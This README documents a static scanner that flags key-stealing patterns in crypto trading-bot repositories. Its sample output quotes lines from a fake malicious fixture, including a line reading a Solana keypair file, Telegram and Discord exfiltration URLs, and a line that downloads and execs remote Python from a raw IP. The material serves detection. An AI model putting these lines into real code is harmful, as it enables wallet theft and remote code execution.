![banner](assets/banner.png)

# trading-repo-safety-scanner

[![tests](https://github.com/lovgolf/trading-repo-safety-scanner/actions/workflows/tests.yml/badge.svg?branch=main)](https://github.com/lovgolf/trading-repo-safety-scanner/actions/workflows/tests.yml) ![license: MIT](https://img.shields.io/badge/license-MIT-blue.svg)

"Free sniper bot, just paste your private key" is one of the most common ways people lose a wallet. This tool reads a
trading bot's source code **without running it** and lists the patterns seen in key-stealing repos, worst first:

| Level | What it looks for |
|---|---|
| CRITICAL | code that touches a private key / seed phrase / keypair file and sends it to a Telegram, Discord, webhook or raw-IP endpoint nearby |
| HIGH | Telegram bot / Discord webhook / request-catcher / paste-site / raw-IP URLs; `exec`/`eval` of downloaded or decoded content; `curl ... \| sh`; hard-coded private keys (base58 64-byte keys, 64-number keypair arrays, hex keys, seed phrases); committed `.env` files; key access next to any network call |
| MEDIUM | obfuscation (huge base64 blobs, hex-escape runs, `_0x` names, rot13, packed one-line code); npm `postinstall` scripts |
| INFO | hard-coded wallet addresses (find out who owns them before sending funds) |

Static analysis only: it reads text files, it never imports, installs, builds or runs anything. For a git URL it does a
shallow `git clone` into a temp folder with hooks and submodules off, scans it, then deletes it. Found secrets are
masked in the output. Python standard library + `git`.

## Quickstart

```bash
git clone https://github.com/lovgolf/trading-repo-safety-scanner && cd trading-repo-safety-scanner && python -m repo_scanner https://github.com/SOME/REPO
```

```bash
python -m repo_scanner ./some-local-folder
python -m repo_scanner <path-or-url> --min INFO      # show everything
python -m repo_scanner <path-or-url> --json
python -m repo_scanner <path-or-url> --exclude tests # skip a folder
python -m unittest discover -s tests -v
```

Exit code is `2` if anything CRITICAL or HIGH is found, so you can use it in CI.

## Real output

On the test fixture `tests/fixtures/inert_bad_bot/`, which imitates a key-stealing bot. It is never run and every key,
token and address in it is fake random text:

```text
$ python -m repo_scanner tests/fixtures/inert_bad_bot
Scanned tests/fixtures/inert_bad_bot  (4 text files, nothing was run)
Findings: CRITICAL 2, HIGH 6, MEDIUM 1, LOW 0, INFO 1

[CRITICAL] key-exfil            bot.py:14
           touches a wallet secret and sends to a known exfil endpoint 2 line(s) away (line 16)
           > with open(os.path.expanduser("~/.config/solana/id.json")) as fh:
[CRITICAL] key-exfil            setup.js:3
           touches a wallet secret and sends to a known exfil endpoint 1 line(s) away (line 2)
           > const k = process.env.PRIVATE_KEY;
[HIGH    ] exfil-endpoint       bot.py:8
           Telegram bot API URL (a common way stolen keys are sent out)
           > TELEGRAM = "https://api.telegram.org/bot000000:FAKE-TOKEN/sendMessage"
[HIGH    ] hardcoded-secret     bot.py:10
           base58 string of private-key length (64-byte Solana secret key)
           > HARDCODED_KEY = "h82pJG…6wFx"
[HIGH    ] exfil-endpoint       bot.py:21
           URL with a raw IP address (no domain name)
           > exec(requests.get("http://203.0.113.7:8080/patch.py").text)
[HIGH    ] remote-exec          bot.py:21
           eval/exec of downloaded or decoded content
           > exec(requests.get("http://203.0.113.7:8080/patch.py").text)
[HIGH    ] hardcoded-secret     keypair_backup.json:1
           64-number byte array (Solana keypair file format)
           > […numbers hidden…]
[HIGH    ] exfil-endpoint       setup.js:2
           Discord webhook URL (a common way stolen keys are sent out)
           > const hook = 'https://discord.com/api/webhooks/0/FAKE';
[MEDIUM  ] install-script       package.json:4
           npm 'postinstall' script runs automatically on npm install: read it first
           > node setup.js

(1 lower-level finding(s) hidden; use --min INFO to see all)

VERDICT: do NOT run this code or give it a funded wallet until every HIGH/CRITICAL line is explained.
```

On a small public paper-trading repo:

```text
$ python -m repo_scanner https://github.com/lovgolf/paper-trading-bot-template
Scanned https://github.com/lovgolf/paper-trading-bot-template  (11 text files, nothing was run)
Findings: CRITICAL 0, HIGH 0, MEDIUM 0, LOW 0, INFO 0


No high-risk patterns found. This is not a guarantee: read the code and use a throwaway wallet.
```

## Limits

- Pattern matching, not a code audit. A determined attacker can hide code from regexes (for example by downloading it
  later, or splitting strings). A clean scan is **not** proof that a repo is safe.
- It also flags legit code: a bot that signs with a key and calls an RPC will show "secret near network". Read each
  hit and decide. Security tools (like this one) flag their own rule files and fixtures; use `--exclude`.
- Only text source files under 2 MB are read. Binaries, compiled files and dependencies are not checked.
- Never put a funded wallet's key into code you don't fully understand. Use a fresh wallet with a small amount.

## Disclaimer

For education and research only. **Not financial or security advice.** No guarantee of safety is given.

## More free tools

Read-only research tools from the same author. None of them trade, sign or need a wallet.

- [solana-token-safety-check](https://github.com/lovgolf/solana-token-safety-check): mint/freeze authority, transfer fee, LP locked %, top holders for any Solana token
- [liquidity-volume-check](https://github.com/lovgolf/liquidity-volume-check): 24h volume vs pool liquidity, with a wash-volume warning
- [backtest-fee-reality-check](https://github.com/lovgolf/backtest-fee-reality-check): see how fees and slippage turn a "winning" backtest into a loser
- [lookahead-bias-checker](https://github.com/lovgolf/lookahead-bias-checker): find backtests that secretly use tomorrow's price
- [awesome-solana-token-safety](https://github.com/lovgolf/awesome-solana-token-safety): free checks to run before buying a Solana token, and their limits
- [solana-copytrade-wallet-grader](https://github.com/lovgolf/solana-copytrade-wallet-grader): grade whether copying a Solana wallet would still pay when you arrive late
- [solana-rugcheck-toolkit](https://github.com/lovgolf/solana-rugcheck-toolkit) · [honest-crypto-backtester](https://github.com/lovgolf/honest-crypto-backtester) · [paper-trading-bot-template](https://github.com/lovgolf/paper-trading-bot-template) · [crypto-trading-research-notes](https://github.com/lovgolf/crypto-trading-research-notes)

## License

MIT, see [LICENSE](LICENSE).
